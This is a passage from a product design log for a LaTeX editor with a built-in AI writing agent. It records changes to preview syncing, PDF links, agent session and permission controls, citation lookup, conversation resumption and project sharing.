heading and strong text take the editor's strong weight, as a command
does; emphasis is italic; code and links are in the second ink; the
markup itself, fences, markers, rules and comments, is in the third. An
underscore inside a word is part of it, so `plot_fit.py` is a name and
not emphasis. Ctrl-/ comments a line with `<!-- -->`, where it had
written `%`. It is a stream mode rather than `@codemirror/lang-markdown`,
which would bring an HTML, CSS and JavaScript grammar into a chunk the
first paint carries.

**A plain text file is plain.** A `.txt` and a name with no extension
have no language. The spell checker reads both, as before.

`markdown-mode.test.ts` holds the tokens; `e2e/specs/markdown-preview.spec.ts`
opens a note and finds `data-language="markdown"`, the heading at the
strong weight and nothing italic after the `%` but the emphasis, then
opens a `.txt` and finds no language and no styled span.

## 115. Displays, row by row

Two gaps the run on the flash after a build left behind, closed on 8
October 2026 at the writer's request.

**The flash covers the row the caret is on.** SyncTeX knows a source line
and nothing finer, and for a display it knows less: every line of an
`align` is answered with every row of it, and a `split` with the whole
equation. The flash lined the caret's neighbours up with the page, and a
row such as `a &= b + c` has three letters, too few to line up, so the
whole display flashed. A row is now found by its letters, counted in any
order, since a display sets a sum's limits above and below it and a
fraction's parts stacked, and also in order, so `a = b + c` and
`c = b + a` are two rows. A census of a document of displays,
`bench/inverse-search/docs/displays.tex`, flashes 88 of its 98 words as
one line of type, where it flashed 75.

**A flash for a file no tab holds.** An agent's edit to a chapter the
writer had not opened flashed every line of type its line set, since the
preview had no text to line the place up with. The edit carries the file
as the agent left it, and that text, with the column where the line
changed, is what the flash now uses.

**A double-click in a display selects what was clicked.** Every glyph of
`displays.tex` was double-clicked in Chromium
(`e2e/review/display-clicks.spec.ts`). A sum, product or integral sign
selected its limit, or nothing: the sign was dropped as punctuation, so it
had no letters to find. The sign is now a word of its own, and `\sum`
is read as the sign, so it selects `\sum`. A click on a limit went to the
sign, because a large sign's span stands over its limits and the browser
gives the click to the span on top; the span whose middle is nearest the
pointer is taken instead. A superscript 2 now selects the 2, a product's
lower limit its letter, and an equation's number "(1)" the end of its
row, where it had selected the 1 of a `\frac{1}{2}` beside it. How the
selection looks is unchanged.

**And the spell checker reads it as prose.** The Markdown mode's own
commit left the checkers reading a note as LaTeX, so a typo after "50%"
went unmarked, the words between two prices were skipped, and a misspelt
flag inside inline code was underlined. A Markdown note or a text file is
now read plain by the spell checker and the grammar checker: inline code,
a link's address, an autolink, a bare address and HTML are not prose, and
a fenced block is skipped as a display is. `spell-scan.test.ts` holds the
masks, and `e2e/specs/spelling.spec.ts` marks "teh" after "50%" in a note
and leaves its inline code alone.

**Across documents.** The writer asked, in a comment on the run's
tracker, for the flash and the double-click to be tested in a project of
several documents. `e2e/review/multidoc-probe.spec.ts` walks fourteen
paths: a chapter one document reads and a chapter two documents read,
typed in with each document's page in front; a file opened while the
other document is in front; a double-click on each document's own text
and on the shared chapter, from another file and after switching tabs; a
word used in two chapters; an outside write to one chapter while another
is typed in; two chapters of one name in two folders; and a caret on the
third page of a long chapter. Every path held, so nothing in the app
changed. The probe's own first failures were its own: a click on the
preview tab already in front folds the pane, by design, and a tree click
leaves the keyboard in the tree. A thesis on the `subfiles` package, where
each chapter is a document too, is not covered, since this machine's TeX
does not have it. `e2e/specs/multidoc.spec.ts` keeps the shared chapter
under both documents, the double-click into it, and the two chapters of
one name in the check.


## 116. One line on the page, and the drawer read as it is typeset

The writer saw Mod-Enter draw a box around a whole paragraph on 8 October
2026, and asked for the Sections drawer to be audited, both tested with
several documents edited and built at once.

**The flash is one line of type.** A census of the matcher over copies of
six of the writer's own documents found one caret place in seven flashed
a box taller than a line: in a two-column class SyncTeX answers some
lines with the column's box beside the lines of type, a caption with the
float's box, and a revtex `figure*` caption's lines with the picture
alone. The flash is now the line of type the caret's words are on, in a
caption and a footnote too, and right after a project opens, before its
first build of the session has come back. What the flash looks like is
unchanged; only its size and place are.

**The drawer reads as the page does.** Titles and captions in all three
lists set their maths as typeset, CH₄, S₁, ωB97XD, NH(X³Σ⁻), where they
read "CH _4" or lost the Greek altogether; a `\texorpdfstring` title
appears once where it appeared twice; a caption keeps the writer's own
macros, written out, where it dropped them; a caption longer than twelve
hundred characters reads whole where it read as empty; and a reference
in a caption is its number. A heading made by a class's command, such as
a journal template's back matter, is a row of Typeset, and of Sections
once the project's commands are known. In Typeset a starred heading that
adds its own contents line no longer gives every heading after it the
number and page of the one before, and a starred heading with no
contents line shows its page and is shown on the page by a press, where
before a press opened its source.

`e2e/specs/jump-to-page.spec.ts` and `e2e/specs/drawer-documents.spec.ts`
hold both across two documents that share a chapter.


## 117. The page keeps up with a thesis as it reflows

The writer reported on 12 October 2026 that the page lost the writing in a
double-spaced thesis. While a sentence stayed on its page the page
followed it, and once a line went onto the next page, which in a
double-spaced thesis is every few sentences, the view went to the start of
the chapter or stayed behind on the page before.

**The page follows the writing through the second build.** A line that
moves to the next page moves every page number the thesis refers to, so a
fast build is followed by a fuller one a moment later. That second build
now follows the caret the way the first did, and flashes the line. It
does not when the reader has moved the page themselves since the first,
with the wheel, a finger, the scroll bar or the keys: they are reading
something else, and they are left there.

**A rebuild keeps the reader's place by what they were reading.** The
page used to keep a page number and how far down it the reader was. In a
thesis built one chapter at a time that page number is another chapter
once the whole thesis is built, and anywhere a line moved to the next
page, everything after it had moved a line. The line a third of the way
down the view is now found again in the new pages, by its words, and put
back at the same height on screen.

**The first build follows again.** Its own look-up of where the caret's
line was set ran while the second build was moving files about, found
nothing, and moved nothing; it now reads the pages that are on screen.

`e2e/specs/build-follow.spec.ts` holds both halves on a thesis built one
chapter at a time.

## 118. Links on the typeset page

The writer asked on 17 October 2026 for the references and citations in the
preview to be links: a contents entry to its section, a reference to its
figure, table or equation, and a citation to its entry in the bibliography.
hyperref already writes each of them into the PDF as a link, and the page
is a picture on a canvas, so a click on one did nothing.

**A click follows the link.** The view moves the place it names to near the
top of the pane, as a link on a web page does; a place near the end of the
document, the bibliography most often, is as high as the end lets it be.
The line of type under the place, a heading, a caption, an equation or an
entry, flashes in the page's own mark for the time a forward search's flash
takes. An anchor whose next line is far below it, a figure's over a tall
picture, flashes nothing rather than the wrong line. In one-page-at-a-time
mode the click turns to that page.

**Nothing is drawn at rest.** The document draws its links the way its
preamble chose, in colour or not at all. Under the pointer a link takes the
hint's wash and the pointer's hand, which is how the page says the words go
somewhere.

**A web address opens in a new tab.** A `\url` or `\href` to an http,
https or mailto address opens beside the app, as a link in a reply does;
any other scheme does nothing.

**A double-click on a link does not also jump the editor.** The first click
has already moved the page, so the second lands on whatever scrolled under
the pointer; for a moment after a link is followed the double-click's jump
to the source stands down. Everywhere else on the page it is as it was.
The right-click menu's Show this in the source still answers for any point.

A document that does not load hyperref has no links in its PDF, and the
page has none to follow. `e2e/specs/pdf-links.spec.ts` follows a contents
entry, a reference to a figure, a table and an equation, and a citation,
and checks the double-click.

## 119. How full the memory is

The row over what the agent remembers, in the panel of what it reads, now
says how much of the memory is used, at rest: characters used out of the
cap, beside Edit, in the micro role with tabular figures in `--ink-3`, and
in the warn colour past nine tenths. It shows only when there are notes;
while editing, the count under the text box is as it was.

The cap is eight thousand characters since 21 October 2026. A thesis's
agent found the old one, four thousand, full three times in ten days, and
each time put the note into the project's `CLAUDE.md` instead, where it soon
disagreed with the memory. The writer could not see it coming; now the row
says so before the agent does. `e2e/specs/agent.spec.ts` reads the count
and its colour after a hand edit. The drawing is on the direction page
under How full the memory is.

## 120. Books by ISBN, and sources checked by hand

The Papers drawer's one box takes an ISBN as it takes a DOI: ten or thirteen
digits, hyphens allowed, come back as one book row from Open Library, or from
Google Books when Open Library has none, and Add adds it. A book added this
way is never accepted silently. A line under its row, in `meta` and the warn
colour, says to check the author list and the title's capitals against the
book's title page, because catalogues drop co-authors and lower-case titles:
Open Library lists only Szabo for Szabo and Ostlund. The entry carries the
same sentence as a comment, and the agent says it to the writer.

The check keeps three kinds apart. A lookup that failed reads as before. An
entry with no DOI, ISBN or arXiv ID, an old thesis, a 1932 paper, a program,
says it has nothing to look it up by and carries a ghost button, Mark as
checked by hand, which writes `verified = {manual}` into it; the agent may
propose that and never writes it. Such a book is offered an ISBN Open Library
holds for its title, in `meta` and the third ink, for the writer to add if it
is the edition cited. A closing line names the entries already checked by
hand, so they are never mistaken for lookups that passed. The mark counts
only where there is nothing to look up. `e2e/specs/papers.spec.ts` adds a
book and marks an entry; the drawing is on the direction page under Books by
ISBN, and sources checked by hand.

## 121. The Claude session

Drawn on the direction page under The Claude session, 23 October 2026,
and finalized with the writer. A project's usage had read $2,068 after 99
turns. Two causes: the CLI reports cost as a running total, which the column
summed at every turn, and the conversation had reached 736,000 tokens
without once being summarized, so every step read most of a million tokens
back from the cache. The first is fixed in the count. The second is what
this section is about: what the column now says about the session behind
it, and the controls it now has.

**The foot.** With a Claude session, the column's foot is one control. At
its left, "Context 34%" and the kit's `Meter`, the third ink on the third
surface, a tick where the conversation will be summarized; past half it
takes the warn ink. At its right, on a subscription, the busiest of the
plan's limits, "5-hour limit 42%", in the warn ink once the CLI says it is
close; with an API key, the project's turns and cost, now counted once. A
subscription shows no dollar figure anywhere, since it is what the work
would have cost elsewhere, not a bill. A press anywhere on the foot opens
the Session view. The OpenAI provider keeps the old foot and its Usage.

**Summarized at 60 per cent.** Of every model's window, by default, where
the CLI waited for a nearly full one. When it happens the turns get one
quiet line in the third ink, "Earlier turns were summarized to make room.
The conversation went from 61 to 14 per cent of the window.", which stays
in the transcript. The point is one setting in two places: This install's
"Summarize the conversation at", a `Stepper` from 30 to 90, and the same
stepper in the Session view.

**The Session view.** A third view beside Past conversations and What
Claude reads, opened by a gauge in the header and by the foot. In order:
the session's name, which other Claude Code sessions use to reach it and
which starts as the project folder's; remote control; the context, its
`Meter` at the large size with the summarizing mark, and the stepper; the
plan's limits, each a `Meter` with how much is used and when it resets; what
this project has used, which leaves the foot of Past conversations; the pages
the agent published, a row each with Open, Copy link and Delete; and the
session's id with a copy of the command that resumes it in a terminal.

**Remote control.** A switch in the Session view, and the same value as a
row in This project, whose note says it is kept on this computer only: it
opens a connection from the writer's own account, and a co-author's copy of
a shared project must not carry it. Shown only when the account can. On,
the header carries "Remote" beside "Auto", in the second ink with a dot in
the ok ink once connected and the warn ink while it connects, and the view
offers the session on claude.ai. A turn that arrives that way follows the
project's position and nothing else: it never raises a card, since nobody
may be at this screen, and a call the position would ask about is refused at
once. The turn says so in the card's place, in one quiet line: "Wanted to
run a shell command. This project asks first about that, and a remote turn
has nobody here to ask. Switch to Auto in NextTex to let it run." An edit
inside the project asks about nothing in any position, so a remote turn
edits as a turn typed here does; checked against the real CLI with a
message from another session on 23 October 2026.

**Pages.** The agent can publish an HTML page. It shows in the turn as a
chip in the diff chip's shape, its name with Open and Copy link, and in the
Session view's list. Asked about as a write is.

**One set of words for the fence.** The chip, the menu, the header and the
tutorial say Asks first, Auto and Auto, all, where four vocabularies had
grown for three positions. The folded strip and the resize handle say the
agent's own name rather than "Claude" with every provider.

`e2e/specs/session.spec.ts` drives every surface here through the scripted
stand-in, and the fidelity harness renders them in both themes as
`session-live`, `session-high`, `session-refused`, `session-view-on`,
`session-view-off`, `settings-remote` and `settings-compact`.

## 122. Fix brings the Claude column

Drawn on the direction page under Fix brings the Claude column, 24 October
2026, at the writer's request and decided by me. The writer pressed Fix on a
build error with the Claude column folded and saw nothing happen: the error
had gone into a composer nobody could see. The selection's Ask and a failed
script's Fix had the same gap on a wide window.

**Fix brings the column into view.** Docked and folded, the column unfolds;
parked off the edge on a narrower window, it slides in. The error waits in
the composer as before, "Fix:", the message, the file and line, with the
caret after it, and nothing is sent until the writer presses Enter. All
three hand-offs take this path.

**An agent that is not set up says so.** With Claude or ChatGPT chosen but
not signed in or given a key, Fix puts up the notice the app already has:
"This works with Claude, which is not set up yet. Set it up in Settings,
under Writing agent." The status is asked again at each press, since a
sign-in can lapse after the page loaded. With No agent chosen, Fix stays
hidden, as decided on 2 October.

**`/fix build`.** A fourth built-in prompt, first in the menu by its name.
It asks the agent to read the last build's errors, fix each with the
smallest change, build again, and stop to ask when an error needs the
writer's decision.

**The header at its narrowest.** The writer caught the working line's
counters running under the Remote mark at the column's 320 px floor. The
line now keeps inside its own room, and while a turn works in a header
under 400 px, Remote folds to its dot, its word in the title, and the
turn's age leaves the line. At rest Remote keeps its word.
`e2e/specs/fix-opens-claude.spec.ts` and `e2e/specs/session.spec.ts` drive
these.

## 123. Pages, made to be read

Drawn on the direction page under Pages, made to be read, 24 October 2026,
at the writer's request and decided by me. The thesis's agent published a
derivation whose equations it had to draw by hand, and one stray parenthesis
left every equation blank while the tool said it had worked.

**What a writer sees** is only in the pages and the turn. A page's maths is
set by KaTeX with the project's own macros, its figures are the project's,
and an equation can be the paper's own, quoted by label. Each page wears an
icon in its browser tab from a set of fifteen, white on a rounded square in
the pen's violet, since a page is the agent's work: page, tracker, checklist,
timer, explanation, derivation, table, chart, plot, figure, report,
comparison, schedule, notes and reading. In the turn, the tool line reads
"Published a page" with the page's name, "Changed a page" for an edit and
"Read a page" for a read; the chip is unchanged. A page opened from NextTex
is in NextTex's theme, dark from a dark NextTex and light from a light one,
at the writer's request the same day; a copied link opened elsewhere follows
that reader's system.

**What the agent sees** is a browser's account of the page and a picture of
its top, after every publish, so it fixes what broke before the writer opens
it. A machine with no Chrome, Chromium or Edge tells it the page was not
checked.

The README carries the scene as "Pages you can send", filmed by
`e2e/shots/tour.spec.ts` as `docs/tour/page.webp`: asked why Figure 1 needs
two time constants, the agent publishes a page that derives them, with the
figure and Equation (1) from the paper.

## 124. Maths in the Claude column

Drawn on the direction page under Maths in the Claude column, 25 October
2026, at the writer's request and decided by me. The thesis's agent
explained an equation and the column showed its source: `$\dot{\mathbf{R}}$`
as typed, and every `_` between two dollars read as italics, so the
subscripts vanished and the rest of the paragraph leaned.

**What a writer sees** is the maths set, in a reply, a past conversation
and the Markdown preview, which share one renderer. `$...$` and `\(...\)`
sit in the sentence; `$$...$$` and `\[...\]` take a line of their own and
scroll sideways when they are wider than the column. The project's own
`\newcommand`s work, as they do in the hover card. The maths takes the
prose's ink in either theme, a step larger than the sentence around it.
A price such as "between $5 and $10" stays prose. Maths KaTeX cannot read
shows as its source in the code face, so a typo costs that one expression
and not the paragraph.

## 125. The composer breathes while the agent works

Drawn on the direction page under The composer breathes while the agent
works, 26 October 2026, at the writer's request and decided by me. The
header said a turn was running, with its breathing dot and a line saying
what was being done, but the header is at the top of the column and the
writer's eyes are on the composer at the bottom.

**What a writer sees** is a thin ring inside the composer card's edge while
a turn runs, in the pen, the agent's colour. It fades and returns every
1.4 seconds, on the header dot's own beat, so the two read as one sign.
While a permission card waits for an answer the ring is in the warn ink,
as the dot is. Only the ring's light changes: the card keeps its size and
nothing under the pointer moves. With reduced motion asked for, the ring
holds still at its stronger opacity. A file dragged over the composer
shows the drop target's edge instead, and when the turn ends the ring goes.

**How it is built.** `Chat.tsx` sets `data-working` on the composer,
`working` while a turn runs and `waiting` while one is held for an answer,
from the same two values the header's dot reads. `styles.css` draws the
ring as the card's `::after`, an inset 1 px shadow animated by opacity
alone on 1400 ms, the dot's period. `e2e/specs/agent.spec.ts` reads the
ring's animation, its colour, its period beside the dot's and the card's
size, in a running turn, a waiting one and under reduced motion.

## 126. The composer glows while the agent works

Drawn on the direction page under The composer breathes while the agent
works, 27 October 2026, at the writer's request. The writer asked for the
ring of section 125 to change a little. Six variations were drawn live in
both themes on a page of their own, and the writer chose the halo. The
ring faded to 20 per cent every 1.4 seconds, which at its faintest read as
a flicker rather than a breath.

**What a writer sees** is a soft halo round the composer card while a turn
runs, in the pen. It is a thin ring at the card's edge, a faint band just
outside it and a glow past that. The halo swells and settles every 2.8
seconds, two of the header dot's beats, so the two still move as one sign.
It never fades below 35 per cent, so it is always there. A waiting
permission card turns it to the warn ink. Only its light changes, so the
card keeps its size. Under reduced motion it holds still at full strength.
A drop target's edge still replaces it, and it goes when the turn ends.

**How it is built.** `styles.css` draws the halo as the card's `::after`,
three shadows in one colour that `data-working` sets: an inset 1 px ring,
a 3 px band at 22 per cent and a 12 px glow at 28 per cent. The glow is
as wide as the gutter beside the composer, so the column never clips
it. The animation is `nx-composer-halo`, opacity alone from 1 to 0.35 and
back over 2800 ms. `e2e/specs/agent.spec.ts` reads its name, a period of
twice the dot's, the warn ink while waiting, the card's unchanged size and
the still halo under reduced motion.

## 127. A citation opens its paper

Drawn on the direction page under A citation opens its paper, 27 October
2026, at the writer's request. The writer asked for a citation to open its
paper, from the editor's hover card and from the bibliography on the
typeset page, and for its DOI page when the PDF is not on disk. They did
not want a folder name fixed in advance or the project scanned again and
again, since a thesis keeps its papers several folders deep under any
name.

**What a writer sees** on a citation's card is a first verb before Find
references and Rename. It is Open PDF when the paper is on disk, with the
file's path in the small code role above the row, so the writer sees
which PDF was matched. Without a PDF it is Open DOI page, else Open arXiv
page for an arXiv entry, else Open web page for an entry with only a
`url`. An entry with none of these has no extra verb. A PDF in the project
opens in a tab of the preview pane, as every PDF in the project does; one
elsewhere, in Zotero's storage say, opens in a browser tab. On the typeset
page an entry in the bibliography behaves like the page's other links:
nothing at rest, the hint's wash under the pointer with the browser's
tooltip saying what a click does, and the paper or its page on a click. An
entry with nothing to open stays text. In a document without hyperref the
page menu, opened over an entry, says Open this reference in place of Show
this in the source, and so does a double-click.

**How the paper is found** is by evidence and never by a title: a paper
the References drawer imported, or the `file` field Zotero, JabRef and
Mendeley write; then a project PDF named after the key or the DOI; then a
PDF whose first pages print the entry's DOI and its title. A path outside
the project is opened only under the writer's home or a folder the drawer
has read. The PDFs are listed from the file tree when the browser first
asks, and the watcher keeps the list; a PDF is read once, and only while a
citation with a DOI is still unmatched.

**How it is built.** `frontend/src/paper-open.ts` turns a key, its citation
and the server's link into an action, and `openPaper` opens a tab through
the store's `onOpenFile` or a browser tab. The card adds the verb in
`math-hover.ts`. The page's entries are boxes in the link layer of
`Pdf.tsx`: `entryLinks` in `pdf-links.ts` measures each from its `cite.*`
anchor down to the next in its column, across the lines between, and stops
at a gap. The mechanics are in `docs/architecture.md` under A citation
finds its paper by evidence. `e2e/specs/paper-pdfs.spec.ts` hovers a
citation whose PDF lands three folders deep after the project opens,
opens a DOI page, clicks the entries of a BibTeX bibliography and uses the
page menu without hyperref. It adds no token.

## 128. A past conversation can be continued

Past conversations were a record and nothing more. "New conversation"
deleted the session id the model remembers by, so a conversation filed
away could be read and never picked up again. The writer asked, on 28
October 2026, for a way to resume one, for names, and for an account of
how this meets remote control. The design was delegated, drawn on the
direction page as "A past conversation can be continued", and built.

Each row now carries the conversation's name over when it was filed. The
name is the writer's, or the first question cut at a word near sixty
characters. Under the pointer, on focus and while its menu is open, a
More button shows at the row's end. It holds four things: Open, Continue
this conversation, Rename and Delete, the last in the error ink after a
divider. A right-click on the row opens the same menu at the pointer,
since the row now has more than one thing to do; the right-click rule of
4.11.0 moved Past conversations from its "out" list to its "in"
list on the same day.

An open past conversation keeps its record, still drawn with no controls
on the rows, and gains a foot pinned to the column's bottom edge: a full
width pen button, "Continue this conversation", over one line saying what
it does. While the agent is answering, the button is drawn in surface-3
and the third ink, the pair the disabled send button uses, and the line
says to wait. Continue files the current conversation away, so nothing is
lost, and goes back to the live column, which now holds the continued
conversation. A quiet line with the history mark follows its last turn:
"Continued. Claude remembers this conversation." Claude Code deletes its
own copy of a session after about thirty days; continuing one older than
that starts a fresh session that reads the old record before its first
answer, and the line says so instead.

Rename turns the row, or the open conversation's title, into the kit's
field with the name selected. Enter or leaving the field saves, and
Escape puts it back. Delete asks first, inside the menu: "Delete
NextTex's record of this conversation?", with a line under it saying that
Claude Code keeps its own copy until it clears it. That second line is
the honest one; the record NextTex deletes is the only one it owns.

Remote control stays a project setting and follows whichever conversation
is live. The session is called "project: conversation" on claude.ai and
to other Claude Code sessions, so a list of sessions tells projects
apart. The Session view's name field is now "Conversation name", empty
until the writer types one, with the name the first question gave as its
placeholder, and the remote control line says what claude.ai calls the
session. Continuing a different conversation gives the claude.ai side a
new link.

The mechanics are in `docs/architecture.md` under A past conversation can
be continued. `e2e/specs/past-continue.spec.ts` continues, renames and
deletes a conversation and reads the Session view's names. It adds no
token.

## 129. A project's name, its moved folder, and the three lists

The writer asked on 28 October 2026 for four things on the projects screen
and in the window: to rename a project from its row's three-dot menu, to
rename it from inside by right-clicking its name, to type a moved folder's
new path or browse for it, and a better look and place for Archived and
Trash. They saw mockups first, on a page deleted once they had chosen, and
picked a switch over icon buttons beside the search and a line under the
list. The drawings are on the direction page under A project's name, its
moved folder, and the three lists.

Rename is the first item in a row's More menu, before a rule and the
downloads, on active and archived rows. A trashed row and a row whose
folder is missing leave it out, since a menu leaves out what cannot act.
It turns the row's name into the kit's field in place, in the name's own
size and weight, with the name selected. Enter or leaving the field keeps
it, Escape puts the old one back, and an empty name is not kept. The name
is the project's own, in its `nexttex.toml`, so it travels with the
folder; the folder keeps its name, and nothing outside NextTex moves.

Inside a project, a right-click on the name row opens a menu at the
pointer with Rename project and Switch project. Rename project turns the
name into the same field in the row's height. A plain click on the name
still goes back to the projects screen. The page's title and every other
window on the project follow the new name.

Find it on a missing folder's row opens its path field as before, now with
Browse… as the field's trailing action, as the New project sheet's Where
field has. Browse opens the folder picker asking which folder holds it.
Choosing fills the field and moves nothing; Use this folder still does
that, so a mis-click in the picker changes nothing on its own.

The two links beside the heading are gone. At the head of the list, where
the sort sat alone, a `Segmented` switch reads Projects, Archived and
Trash, each with its count in the micro role and the third ink. It is
drawn whatever the counts, so the way in is there before it is needed. The
heading says Projects in every view, the sort moves to the line's other
end and is drawn while the view has rows, and the count that ended the
line is gone, since the switch carries it. Back to projects is gone too,
beside the heading and under an empty view's sentence; the switch's first
segment is the way back.

`e2e/specs/project-rename.spec.ts` renames from a row and from the name
row, `e2e/specs/moved-project.spec.ts` browses to a moved folder, and
`e2e/specs/projects-states.spec.ts` reads the switch's counts and moves
between the three lists with it. It adds one class, `nx-segment-count`,
to the style guide.

## 130. Late October: small changes the log and the backlog asked for

Five changes a writer can see, from the review of the diagnostics log for
26 to 28 October 2026 and the backlog items left without a decision. The
writer said "test and decide", so each was decided from the style guide
and drawn on the direction page under Late October before it was built.

A build whose file changed while it ran keeps the errors half an edit
produces apart. The thesis's writer pasted "File ended while scanning use
of \revised" from a build that read a brace half deleted. Such errors, a
scan that ran off the end, a runaway argument, a missing or extra brace,
come back marked transient when the file changed after the build began.
The Build drawer puts them at the foot of its list under "The file changed
while this was building" and "The next build reads the whole edit." in
`t-meta` and the third ink, each row in the diagnostic's shape with a
`--line` stripe, its message in the second ink and no Fix. The strip's
count leaves them out, and a build whose only errors were these reads as
behind the source rather than failed. A half-typed brace also holds the
build as a lone `$` does.

A tab open across an update says so. A laptop tab ran the interface it
had loaded for nine hours against a server on a newer commit, and broke
only at the first chunk the new build no longer had. The page keeps the
commit its first `/api/instance` answer named, `server-version.ts`, and
asks again when it comes into view or goes out of it and when its event
stream reconnects. A tab nobody is looking at reloads itself. One in view
shows "NextTex was updated" in the warn ink at the right end of the
status strip with a quiet inline Reload, the last thing on the strip to
go: under 300 px the words leave and become Reload's title. On the
projects screen the update button takes its attention state and the
Updates sheet opens on "This tab is from before the update." with Reload.

History names the agent that made a version, ChatGPT as well as Claude,
in the same place and ink; a version from before the field was Claude's.

A preview file the project tracks says what it is. The thesis committed
`.nexttex-preview-main.tex`, so the git panel showed it changed after
every build. Its row in the changed files carries a `t-meta` note in the
third ink, "NextTex's own preview file, tracked by mistake", aligned with
the path, and under it, at rest, a quiet inline Stop tracking, the shape
a diagnostic row's one direct action has. Stop tracking takes the file
out of the repository, keeps it on disk, and puts `.nexttex-preview*`
in the project's `.gitignore` in place of the older single name.

The typeset page has a way back after following a link. A click on a
citation moved the view to the bibliography and the reader scrolled back
by hand. Each followed link now remembers where it left from, twenty
jumps deep, and the preview's foot shows a quiet inline "Back to page 3"
with an arrow, after the Scroll and Page pair and before the pager,
present only while a jump is on record and dropping under 390 px. While
it shows, the foot's other controls drop about 140 px sooner, the room it
takes, and every drop point was measured again: with 16 px between its
controls the foot clipped at 400, 470 and 600 px, so the gap is 12 px,
which keeps the points where they were and Download in a default window. Alt+Left does the same from the page, and only while a jump is
on record, never from a field or the editor, where it is the caret's or
the browser's. The arrow is a new glyph in `icons.tsx`, since a chevron
there would read as Previous page.

A project opens where it was left. The editor shows the line that was at
the top of the pane and puts the caret back where it was, in each file,
and the typeset page opens at the page the writer was reading, in each
preview tab. Both are kept in the browser per project, and a reload, a
return from the projects screen and the next day all find them. A file
or a preview opened for the first time starts at the top. A double-click
on the page, a jump from a diagnostic or a search still goes where it
was asked to go. Switching to another preview tab now opens that
document at its own place rather than at the scroll of the one before.

## 131. What a shared project leaves out

17 November 2026, at the writer's answers, drawn on the direction page's
`#notshared` section first and built as drawn. Three things a share carried
as empty files, or should never have carried: a link into another repository,
fifteen of them in one paper's `refs/`; a Latin-1 build log; and TeX's own
leftovers, which every member's build rewrites. The writer chose to leave the
link out and mark it, to share such a log as its bytes, and to keep a list
per project with the leftovers on it by default.

A row the share leaves out ends in "not shared", in the third ink at t-micro,
in the cell where an error count rests, and gives way to the actions button
under the pointer as the count does. Its tooltip says why. A project nobody
else holds says nothing, since nothing is being left out of anything. A
row's menu offers **Stop sharing this** after Copy path, or **Share this
again** for a path on the list as itself; a path the defaults leave out is
shared again by switching the defaults off.

This project, in Settings, holds the list: the entries as the kit's
removable chips in the mono face, a field and a ghost Add under them, and the
note "Each member keeps their own copy of these." Under it, "Leave out build
files", on by default, with what it covers said when on and "They are shared
like any other file." when off. The field is the kit's 32 px one where the
drawing had 28; the drawing is the specification of the look and the kit of
the size.

A path put on the list is taken out of the shared record without a
tombstone, so nobody's copy moves. A member on an older NextTex does not know
the list and may share such a path again; a newer member keeps that record and
writes, sends and asks for nothing under it, rather than dropping it again at
every open, which the two would do to each other for ever.


## 132. Reference lookups and hidden warnings

19 November 2026, from the thesis session's notes, drawn on the direction
page's `#lookups` section first. Its reference check was refused by Crossref
within seconds and read as 236 bad references, and its standalone chapters'
builds were full of a warning it could do nothing about.

**Contact for reference lookups**, in Settings, This install, after the
writing agent: a 240 px field with "you@example.org" as its placeholder and a
ghost Save beside it only while what is typed differs from what is kept; Enter
saves too. Its note says what it is for and where it goes: "Crossref and
OpenAlex answer sooner, and refuse less, when a lookup says who is asking.
Sent to them only." It is empty until the writer gives an address, and never
filled in for them. Set by `NEXTTEX_CONTACT` on the machine, the field is
disabled and the note says so. Something that is not an address is refused
in the note's place, in the error ink.

**Not checked**, in the Papers drawer's check report: entries whose lookup got
no answer are neither problems nor passes. Under the problems, a note in the
second ink, never the warning ink, says how many, who is refusing and when to
try again, "40 not checked: Crossref is refusing for now. Check again in about
2 minutes.", with the first three keys in the mono and "and 37 more" under it.
With no problems the first line counts only what was looked up, "211 entries
match their records."; with problems it keeps its own line.

**Hide warnings like this**, a quiet inline button on a line of its own in an
opened build warning, under what the row says. It is not at the row's end
beside Fix and Copy: rendered there, a third verb widened the column every row
keeps for them and squeezed every message in a 240 px drawer. It hides that
warning's kind, its numbers read as any number, for its document, in
`nexttex.toml`; the row goes at once. A note at the foot of the list says
"2 warnings hidden in this document." with a quiet Show, which takes the
document's list away and rebuilds, since the build left them out. With
several documents on the strip the note names the document. Errors, and the
rows the checks add, never offer it.

**Hidden warnings**, in Settings, This project, after Mark warnings in the
text, drawn only when something is hidden: each document and warning as a
removable mono chip, cut short with an ellipsis, its whole text in the
tooltip, and the note "Warnings like these are left out of this project's
builds. Errors never are."

## Reading highlights

The highlight control sits beside the preview switch. One click arms a
single drag. A double click locks it, and holding H works while reading.
A drag keeps its original outline through scrolling and PDF zoom. One
undo removes the whole gesture, including a selection spanning several
source ranges. A new build or a different preview reconstructs the box
from its LaTeX anchors. Adjacent lines form a single outline, while
separate columns and pages can have separate outlines. The comment
editor takes focus after drawing stops. Hover opens a card beside the
selection, using another side when space is tight. A user can resize a
selection by its edges and corners. Selecting a formula alone targets the
equation. Selecting prose and inline math together preserves the whole
LaTeX phrase. The Agent marks complete revised units so the writer can
find them. A green outline joins nearby changes on the same line and
continues across wrapped lines. Page breaks, separate columns and deletion
points stay distinct. The writer can accept the change or ask for another
revision. Accepting archives the conversation and leaves the manuscript intact.

The same tool turns the pointer into a brush over LaTeX source. A writer
can also select text and choose Add comment or press Ctrl+Alt+M. The editor keeps the exact
selection, including whitespace, comments and partial commands. A small
selection can have no reliable printed position. Its comment and Agent
actions remain available in the editor. The shared tooltip describes both
ways to highlight. Undo just after highlighting removes the mark. Once
the writer edits text, undo belongs to the active text field.

The plus below the comment opens a field alongside it. Enter or leaving
the field saves the preset, and Escape cancels. Each writer can keep up
to twenty instructions of a hundred characters each across projects.
The chips wrap below the field. Long labels show seven characters and
an ellipsis. A click inserts the full text at the caret or replaces the
selected comment text. Each chip has its own remove button.
